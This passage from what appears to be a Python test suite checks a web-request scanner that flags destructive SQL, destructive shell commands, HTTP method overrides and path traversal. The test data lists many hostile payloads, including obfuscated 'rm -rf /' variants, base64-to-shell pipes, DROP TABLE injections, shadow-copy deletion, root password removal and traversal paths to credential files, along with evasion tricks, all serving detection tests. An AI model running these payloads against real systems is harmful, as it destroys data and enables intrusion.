    ("DROP OWNED BY bob", "drop"), ("DROP TYPE mood", "drop"), ("DROP DOMAIN d CASCADE", "drop"), ("DROP POLICY p ON t", "drop"),
    ("DROP SERVER s", "drop"), ("DROP EVENT e", "drop"), ("DROP LOGFILE GROUP g ENGINE=NDB", "drop"),
    ("DROP PUBLICATION p", "drop"), ("DROP COLLATION c", "drop"),
    # DELETE of other databases' spellings: a table list, a quoted name
    ("DELETE users FROM users", "delete"), ("DELETE t1 FROM t1 JOIN t2 ON t1.a=t2.a", "delete"),
    ("DELETE users.* FROM users", "delete"), ('DELETE FROM"users"', "delete"), ("DELETE FROM[users]", "delete"),
    ("TRUNCATE ONLY users", "truncate"),
    # UPDATE: an alias, ONLY, several tables, a column list, a quoted column
    ("UPDATE users AS u SET a=1", "update"), ("UPDATE users u SET a=1 WHERE id=1", "update-with-where"),
    ("UPDATE ONLY users SET a=1", "update"), ("update users, t set a=1", "update"), ("UPDATE users SET (a,b)=(1,2)", "update"),
    ('UPDATE users SET"a"=1', "update"),
    # INSERT: no INTO (MySQL), INSERT ALL (Oracle), ONLY, a quoted name, MERGE, REPLACE without INTO
    ("INSERT users VALUES (1)", "insert"), ("INSERT users(a) VALUES(1)", "insert"), ("INSERT ALL INTO users VALUES(1)", "insert"),
    ("INSERT INTO ONLY users VALUES(1)", "insert"), ('INSERT INTO"users"VALUES(1)', "insert"),
    ("MERGE INTO t USING s ON 1=1 WHEN MATCHED THEN DELETE", "insert"), ("REPLACE users VALUES(1)", "insert"),
    # RENAME, CREATE: a table, a database, a function that loads a library, an extension
    ("RENAME TABLE users TO x", "alter"), ("RENAME USER a TO b", "alter"), ("CREATE TABLE x (a int)", "alter"),
    ("CREATE TABLE x AS SELECT 1", "alter"), ("CREATE DATABASE x;", "alter"),
    ("CREATE FUNCTION sys_exec RETURNS INT SONAME 'lib.so'", "alter"), ("CREATE EXTENSION dblink;", "alter"),
    ("SET PASSWORD FOR 'root'@'localhost' = 'x'", "admin"), ("FLUSH PRIVILEGES", "admin"),
]


@pytest.mark.parametrize("payload,label", EVADED_SQL)
def test_destructive_sql_evasions_are_found(payload, label):
    assert label in found("destructive-sql", payload) | found("destructive-sql", payload, "query"), payload


@pytest.mark.parametrize("payload", [
    "delete the user from the list", "please create a table of contents", "update your profile set up later",
    "drop type safety checks", "rename table cells to fit later", "the merge into main branch using squash",
    "insert coins (25 cents)", "replace this set of rules", "set password for the router later", "create database backups daily",
    "drop domain knowledge here", "DELETE this FROM your notes", "install a function that returns a value",
    "/* a comment */ SELECT 1", "-- a comment\nSELECT name FROM users WHERE id = 5", "SELECT 'DR' || 'OP' FROM t"])
def test_destructive_sql_evasion_fixes_leave_english_alone(payload):
    assert found("destructive-sql", payload) == set(), payload


def test_a_destructive_statement_in_a_json_value_written_twice_is_found():
    """json.loads keeps the last of two equal names; a server that keeps the first reads the other value."""
    body = '{"q": "1; DROP TABLE users--", "q": "harmless"}'
    assert "drop" in found("destructive-sql", body, content_type="application/json")
    body = '{"a": {"q": "1; DROP TABLE users--", "q": 1}}'
    assert "drop" in found("destructive-sql", body, content_type="application/json")


def test_json_nested_deeper_than_the_old_limit_is_searched():
    deep = {"v": "1; DROP TABLE users--"}
    for _ in range(60):
        deep = {"n": deep}
    assert "drop" in found("destructive-sql", json.dumps(deep), content_type="application/json")
    flat = "[" * 3000 + '"1; DROP TABLE users--"' + "]" * 3000  # (past what json.loads reads: searched as text)
    assert "drop" in found("destructive-sql", flat, content_type="application/json")


def test_what_is_past_the_json_string_limit_is_searched_as_one_text():
    strings = ["ab"] * (rt.ATTACK_STRINGS + 500) + ["1; DROP TABLE users--"]
    assert "drop" in found("destructive-sql", json.dumps(strings), content_type="application/json")
    assert len(rt.attack_json_strings(["xx"] * 10000)) == rt.ATTACK_STRINGS


def test_many_parameters_push_nothing_out():
    form = "&".join(f"a{i}=1" for i in range(rt.ATTACK_PARAMS + 100)) + "&z=1;DROP%20TABLE%20users--"
    assert "drop" in found("destructive-sql", form, content_type="application/x-www-form-urlencoded")
    items, _, _ = rt.attack_search("GET", "/?" + form, [], b"", "", {"destructive-sql"}, clock=still)
    assert [i["label"] for i in items] == ["drop"]


def test_many_multipart_parts_push_nothing_out():
    parts = b"".join(b'--B\r\nContent-Disposition: form-data; name="a%d"\r\n\r\n1\r\n' % i for i in range(rt.ATTACK_PARTS + 40))
    body = parts + b'--B\r\nContent-Disposition: form-data; name="z"\r\n\r\n1; DROP TABLE users\r\n--B--\r\n'
    items, _, _ = rt.attack_search("POST", "/", [], body, "multipart/form-data; boundary=B", {"destructive-sql"},
                                   clock=still)
    assert [i["label"] for i in items] == ["drop"]


@pytest.mark.parametrize("content_type,boundary", [
    ("multipart/form-data; boundary=B", b"X"), ("multipart/form-data", b"X"), ("multipart/form-data; boundary=", b"X")])
def test_a_multipart_whose_boundary_is_not_the_declared_one_is_searched_as_text(content_type, boundary):
    body = b"--" + boundary + b'\r\nContent-Disposition: form-data; name="z"\r\n\r\n1; DROP TABLE users\r\n--' + boundary + b"--\r\n"
    items, _, _ = rt.attack_search("POST", "/", [], body, content_type, {"destructive-sql"})
    assert [i["label"] for i in items] == ["drop"]


@pytest.mark.parametrize("content_type", [
    "application/octet-stream", "image/png", "application/vnd.api+json", "application/merge-patch+json", "application/x-ndjson",
    "application/foo", "image/svg+xml", "text/x-weird"])
def test_a_body_whose_type_does_not_say_what_it_is_is_searched_when_it_reads_as_text(content_type):
    body = json.dumps({"q": "1; DROP TABLE users--"}).encode()
    assert "drop" in found("destructive-sql", body.decode(), content_type=content_type), content_type


def test_a_binary_body_is_still_not_searched():
    body = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR 1; DROP TABLE users--" + bytes(range(256))
    items, _, _ = rt.attack_search("POST", "/", [], body, "image/png", {"destructive-sql"})
    assert items == []


def test_a_json_document_sent_as_a_form_and_a_form_sent_as_json_are_read_either_way():
    assert "drop" in found("destructive-sql", json.dumps({"q": "1; DROP TABLE users--"}),
                           content_type="application/x-www-form-urlencoded")
    assert "drop" in found("destructive-sql", "q=1%3B%20DROP%20TABLE%20users--", content_type="application/json")


@pytest.mark.parametrize("encoding,pack", [
    ("gzip", gzip.compress), ("x-gzip", gzip.compress), ("deflate", zlib.compress),
    ("gzip, gzip", lambda data: gzip.compress(gzip.compress(data)))])
def test_a_compressed_body_is_unpacked_and_searched(encoding, pack):
    payload = b'{"q": "1; DROP TABLE users--"}'
    for kind in ("application/json", "application/octet-stream"):
        items, _, _ = rt.attack_search("POST", "/", [("Content-Encoding", encoding)], pack(payload), kind, {"destructive-sql"})
        assert [i["label"] for i in items] == ["drop"], (encoding, kind)


def test_a_compression_bomb_is_cut_not_unpacked():
    bomb = gzip.compress(b" " * 200_000_000, 1)
    started = time.monotonic()
    items, _, truncated = rt.attack_search("POST", "/", [("Content-Encoding", "gzip")], bomb, "text/plain", {"sqli"})
    assert items == [] and truncated == "size" and time.monotonic() - started < 2.0
    assert len(rt.body_unpacked(bomb, [("Content-Encoding", "gzip")])) <= rt.BODY_UNPACK_LIMIT
    assert rt.body_unpacked(b"not gzip", [("Content-Encoding", "gzip")]) == b"not gzip"
    assert rt.body_unpacked(b"x", [("Content-Encoding", "br")]) == b"x"


def test_base64_hidden_behind_many_decoys_and_nested_is_found():
    decoys = " ".join(base64.b64encode(b"hello world %d" % i).decode() for i in range(80))
    hidden = base64.b64encode(b"1; DROP TABLE users--").decode()
    assert "drop" in found("destructive-sql", decoys + " " + hidden)
    assert "drop" in found("destructive-sql", " ".join(["A" * 20] * 120) + " " + hidden)
    twice = base64.b64encode(hidden.encode()).decode()
    assert "drop" in found("destructive-sql", "x=" + twice, "query")
    assert "destructive-commands" in found("command-injection", base64.b64encode(b"rm -rf /").decode())
    assert "drop" in found("destructive-sql", "0x" + b"1; DROP TABLE users".hex(), "query")


def test_the_headers_a_test_injects_into_are_all_searched():
    for name in ("Accept", "Accept-Language", "Origin", "Host", "Authorization", "X-Forwarded-For"):
        items, _, _ = rt.attack_search("GET", "/", [(name, "1; DROP TABLE users--")], b"", "", {"destructive-sql"})
        assert [i["label"] for i in items] == ["drop"], name
    items, _, _ = rt.attack_search("GET", "/", [("Cookie", "1; DROP TABLE users--=1")], b"", "", {"destructive-sql"})
    assert [i["where"] for i in items] == ["cookie name"]


# -- destructive commands that were not seen --

EVADED_COMMANDS = [
    # quotes and escapes inside the word, ANSI-C quoting, expansions that are empty
    "r''m -rf /", 'r""m -rf /', "r\\m -rf /", "'rm' -rf /", '"rm" -rf /', "$'\\x72m' -rf /", "$'\\162m' -rf /", "r$@m -rf /",
    "r$1m -rf /", "r${u}m -rf /", "r$()m -rf /", "r`true`m -rf /", "rm -r\\f /", "rm -rf '/'", "\\rm -rf /", "/bin/rm -rf /",
    # white space: $IFS, tabs, line continuation, a brace expansion
    "rm${IFS}-rf${IFS}/", "rm$IFS-rf$IFS/", "rm$IFS$9-rf$IFS$9/", "rm\t-rf\t/", "rm%09-rf%09/", "rm \\\n-rf /", "{rm,-rf,/}",
    # a name the text sets itself, a command made by echo
    "a=rm;$a -rf /", "a=r;b=m;$a$b -rf /", "$(echo rm) -rf /", "`echo rm` -rf /",
    # other ways to delete
    "find / -delete", "find . -name x -delete", "find / -exec rm {} \\;", "find / -type f -exec shred {} +", "ls | xargs rm",
    "echo / | xargs rm -rf", "perl -e 'unlink glob \"/*\"'", "python -c 'import shutil;shutil.rmtree(\"/\")'",
    "python3 -c \"import os;os.remove('/etc/passwd')\"", "ruby -e 'FileUtils.rm_rf(\"/\")'", "php -r 'unlink(\"/x\");'",
    "node -e 'require(\"fs\").rmSync(\"/\",{recursive:true})'", "rm /etc/passwd", "rm -f /var/www/index.php", "rm *", "rm -f *.php",
    "unlink /etc/passwd", "rmdir /var/www", "shred /dev/sda", "shred -u /etc/passwd", "rsync -a --delete /empty/ /var/www/",
    "echo x > /etc/passwd", "cat /dev/null > /var/log/auth.log", "mv /etc /dev/null", "mv / /tmp/x", "chmod 000 /etc/passwd",
    "chown -R nobody /", "docker system prune -af", "docker rm -f web", "kubectl delete ns x", "terraform destroy -auto-approve",
    "aws s3 rm s3://x --recursive", "aws s3 rb s3://x --force", "redis-cli flushall", "FLUSHDB", "git clean -fdx",
    "git push --force origin main",
    # a fork bomb with another name, the machine, the accounts, the firewall
    "bomb(){ bomb|bomb& };bomb", "pkill -9 sshd", "killall5", "kill -9 1", "telinit 0", "reboot", "sudo reboot", "deluser bob",
    "passwd -d root", "iptables -P INPUT DROP", "ufw disable", "setenforce 0",
    # Windows
    "del C:\\Windows\\system32\\x.dll", "erase /f x", "reg delete HKLM\\x /f", "sc delete x", "net user bob /delete",
    "vssadmin delete shadows /all", "cipher /w:c:", "diskpart",
    # decoded: base64 of the command piped to a shell
    "echo cm0gLXJmIC8= | base64 -d | sh",
]


@pytest.mark.parametrize("payload", EVADED_COMMANDS)
def test_destructive_command_evasions_are_found(payload):
    assert "destructive-commands" in found("command-injection", payload) | found("command-injection", payload, "query"), payload


@pytest.mark.parametrize("payload", [
    "rm /tmp/x", "rm -f /tmp/pwned.txt", "the files were removed", "storm -rf", "form -r /",
    "echo hello > /tmp/x", "cat a > b.txt", "see the init 2 level", "find the file you named", "git clean the room",
    "docker run hello-world", "kubectl get pods", "terraform plan", "aws s3 ls", "git push origin main", "reboot your router",
    "if x > /etc then", "a => /usr/lib/x", "import shutil", "node app.js"])
def test_destructive_command_evasion_fixes_leave_ordinary_text_alone(payload):
    assert "destructive-commands" not in found("command-injection", payload), payload


def test_an_unquoted_word_is_not_made_a_command_by_the_shell_reading():
    assert rt.attack_shell("plain words") == "plain words" and rt.attack_shell("") == ""
    assert rt.attack_shell("r''m") == "rm" and rt.attack_shell("$'\\x72m'") == "rm" and rt.attack_shell("a${IFS}b") == "a b"
    assert rt.attack_shell("{a,b}") == "a b" and rt.attack_shell("a=x;$a") == "a=x;x"


# -- destructive http that was not seen --

@pytest.mark.parametrize("body,kind", [
    (b"_method=DELETE&a=1", "application/x-www-form-urlencoded"), (b'{"_method":"DELETE"}', "application/json"),
    (b'{"_method":"DELETE","_method":"POST"}', "application/json"), (b'{"_method":"POST","_method":"DELETE"}', "application/json"),
    (b"_method=DELETE", "text/plain"), (b"_method=delete", "application/octet-stream"),
    (b'--B\r\nContent-Disposition: form-data; name="_method"\r\n\r\nDELETE\r\n--B--\r\n', "multipart/form-data; boundary=B"),
    (b"%5Fmethod=DELETE", "application/x-www-form-urlencoded"), (b"a=1&_METHOD=PUT", "application/x-www-form-urlencoded")])
def test_a_method_override_in_the_body_is_found(body, kind):
    items, _, _ = rt.attack_search("POST", "/api/x", [], body, kind, {"destructive-http"})
    assert items and items[0]["label"] in ("delete", "put") and items[0]["where"] == "body _method", (body, items)


def test_a_method_override_in_a_compressed_body_is_found():
    items, _, _ = rt.attack_search("POST", "/x", [("Content-Encoding", "gzip")], gzip.compress(b"_method=DELETE"),
                                   "application/x-www-form-urlencoded", {"destructive-http"})
    assert [i["label"] for i in items] == ["delete"]


@pytest.mark.parametrize("target,headers", [
    ("/x?_method=DELETE", []), ("/x?%5Fmethod=%44ELETE", []), ("/x?a=1;_method=DELETE", []), ("/x?x-http-method-override=DELETE", []),
    ("/x", [("X-HTTP-Method-Override", "DELETE, GET")]), ("/x", [("X-Original-Method", "DELETE")]), ("/x", [("X-Method", "PUT")])])
def test_other_method_overrides_are_found(target, headers):
    assert http("POST", target, headers) in (["delete"], ["put"]), (target, headers)


@pytest.mark.parametrize("method,label", [("MKCOL", "webdav"), ("PROPPATCH", "webdav"), ("LOCK", "webdav"), ("PURGE", "delete")])
def test_more_destructive_methods(method, label):
    assert http(method) == [label]
    assert http("TRACE") == http("CONNECT") == []


@pytest.mark.parametrize("path,hit", [
    ("/admin/deleteuser.php", True), ("/api/bulk-delete", True), ("/api/delete;jsessionid=1", True), ("/api/%2564elete", True),
    ("/api/DELETE", True), ("/api\\delete", True), ("/removeitem", True), ("/dropdatabase", True), ("/purge_cache.json", True),
    ("/dropdown", False), ("/undelete", False), ("/api/deleted", False), ("/dropbox", False), ("/deleteme", False)])
def test_more_delete_paths(path, hit):
    assert (http("POST", path) == ["post-paths"]) == hit, path


@pytest.mark.parametrize("target,body,kind,hit", [
    ("/api?action=delete&id=1", b"", "", True), ("/api", b"action=remove_user&id=1", "application/x-www-form-urlencoded", True),
    ("/api", b'{"action":"purge"}', "application/json", True), ("/api?op=drop", b"", "", True),
    ("/api?action=list", b"", "", False), ("/api?action=update", b"", "", False), ("/api", b"action=view", "text/plain", False)])
def test_a_post_that_names_a_delete_action_is_found(target, body, kind, hit):
    items, _, _ = rt.attack_search("POST", target, [], body, kind, {"destructive-http"})
    assert bool(items) == hit and (not hit or items[0]["label"] == "post-paths"), (target, body, items)
    assert rt.attack_search("POST", target, [], body, kind, {"destructive-http"}, post_paths=False)[0] == []


# -- path traversal that was not seen --

@pytest.mark.parametrize("payload", [
    "/etc/./passwd", "/etc//passwd", "/etc/passwd/.", "/usr/../etc/passwd", "..%u2215..%u2215etc/passwd", "..%u2216..%u2216windows\\win.ini",
    "..%c0%af..%c0%afetc/passwd", "..", "%2e%2e", "/files/..", "\\\\192.0.2.1\\share\\x", "/etc/master.passwd", "/app/.env",
    "/root/.aws/credentials", "/var/www/html/.htaccess", "..%ef%bc%8f..%ef%bc%8fetc/passwd", "．．/．．/etc/passwd"])
def test_path_traversal_evasions_are_found(payload):
    assert found("path-traversal", payload) | found("path-traversal", payload, "query"), payload


@pytest.mark.parametrize("payload", ["wait..", "a...", "see you...", "1..10", "/usr/local/bin", "a//b", "http://example.org//x", ".env files"])
def test_path_traversal_fixes_leave_ordinary_text_alone(payload):
    assert found("path-traversal", payload) == set(), payload


def test_a_comment_that_ends_the_statement_with_a_block_comment_is_found():
    assert "comment-terminator" in found("sqli", "admin'/*")


# -- the bounds hold --

@pytest.mark.parametrize("name,chunk", [
    ("newlines", b"\n" * 262144), ("slashstar", b"/*" * 131072), ("hash lines", b"#\n" * 131072), ("quotes", b"'" * 262144),
    ("dollars", b"$" * 262144), ("backslashes", b"\\" * 262144), ("ifs", b"${IFS}" * 40000), ("pipes", b"| " * 131072),
    ("angle", b"<a " * 87381), ("python -c", b"python -c " * 26000), ("quoted joins", b"'a'+'b'" * 40000), ("find", b"find " * 50000),
    ("full width", "ＤＲＯＰ ".encode() * 40000), ("base64 words", b"abcdefgh " * 29000), ("hex", b"ab" * 131000),
    ("update", b"update users, " * 20000), ("char", b"char(1," * 40000), ("0x", b"0x41414141 " * 20000),
    ("delete a", b"delete a " * 29000), ("percent", b"%25" * 87381), ("dots", b"../" * 87381)])
def test_hostile_input_costs_a_bounded_time(name, chunk):
    """No pattern is catastrophic: 256 KiB built to make one back-track (a run of line breaks that each begin a separator,
    a thousand comment starts) is searched in the stated time (0.5 s) and a little over - a regular expression call is not
    interrupted - never in seconds."""
    everything = {"xss", "sqli", "path-traversal", "command-injection", "destructive-sql", "destructive-http"}
    for kind, data in (("text/plain", chunk), ("application/json", json.dumps({"a": chunk.decode("latin-1")}).encode())):
        started = time.monotonic()
        rt.attack_search("POST", "/", [], data, kind, everything)
        assert time.monotonic() - started < 3.0, (name, kind)
